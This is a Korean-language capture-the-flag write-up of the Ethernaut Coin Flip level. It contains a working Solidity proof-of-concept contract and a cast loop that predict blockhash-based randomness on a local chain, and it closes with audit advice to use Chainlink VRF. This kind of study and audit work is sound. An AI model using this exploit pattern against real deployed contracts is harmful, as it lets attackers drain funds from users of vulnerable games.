# Ethernaut Level 3: Coin Flip

> 한 줄 요약: **블록 값으로 만든 "난수"는 공격 컨트랙트가 같은 트랜잭션 안에서 똑같이 계산하면 100% 맞힌다.**

## 목표
10번 연속으로 동전 앞뒤 맞히기

## 코드 (핵심)
```solidity
function flip(bool _guess) public returns (bool) {
    uint256 blockValue = uint256(blockhash(block.number - 1));
    if (lastHash == blockValue) revert();
    lastHash = blockValue;
    uint256 coinFlip = blockValue / FACTOR;
    bool side = coinFlip == 1 ? true : false;
    if (side == _guess) { consecutiveWins++; return true; }
    else { consecutiveWins = 0; return false; }
}
```

## 생각 순서
1. 처음 기억: "값이 맞을 때만 되는, Lottery 같은 운 문제" → 아니다. **매번 100%**.
2. 재료 = 직전 블록 해시(이미 만들어져 누구나 앎) + 코드에 적힌 `FACTOR`.
3. 공격 컨트랙트가 **같은 트랜잭션 안에서** 같은 공식을 돌리면 결과가 반드시 같다 → 답을 보고 시험 치기.
4. `lastHash`: 같은 블록에서 두 번 부르면 revert → 10연승 = **블록 10개, 트랜잭션 10번**. 한 tx 안의 반복문으로는 불가.
5. 틀리면 연승이 0으로 초기화.

## PoC (Foundry)
```solidity
contract CoinFlipAttack {
    uint256 constant FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    function attack(CoinFlip target) external {
        uint256 blockValue = uint256(blockhash(block.number - 1));
        uint256 coinFlip = blockValue / FACTOR;
        bool side = coinFlip == 1 ? true : false;
        target.flip(side);
    }
}

function testWinTenTimes() public {
    for (uint256 i = 0; i < 10; i++) {
        vm.roll(block.number + 1);   // 다음 블록 = 다음 트랜잭션
        att.attack(level);
    }
    assertEq(level.consecutiveWins(), 10);
}
```
- `vm.roll`을 지우면: 1번째는 성공, **2번째에서 lastHash와 같아 revert**.

## 게임 화면 (로컬 체인)
```bash
for i in $(seq 1 10); do
  cast send <공격 컨트랙트> "attack(address)" <인스턴스> \
    --rpc-url http://127.0.0.1:8545 --unlocked --from 0xf39F...2266
done
```
- anvil은 트랜잭션마다 블록을 하나 만든다 → `blockNumber 1634 → 1635…` = 진짜 체인이 `vm.roll`을 대신.
- `(await contract.consecutiveWins()).toString()` → `"10"` → Submit.

## 감사 체크
- `blockhash`, `block.timestamp`, `prevrandao`로 난수를 만들지 않나 → 약한 난수 (High). 해결: Chainlink VRF.

## 리포트 한 줄
**[H-1] `CoinFlip::flip` derives randomness from the previous blockhash, so an attacker contract can compute the result in the same transaction and win every time**
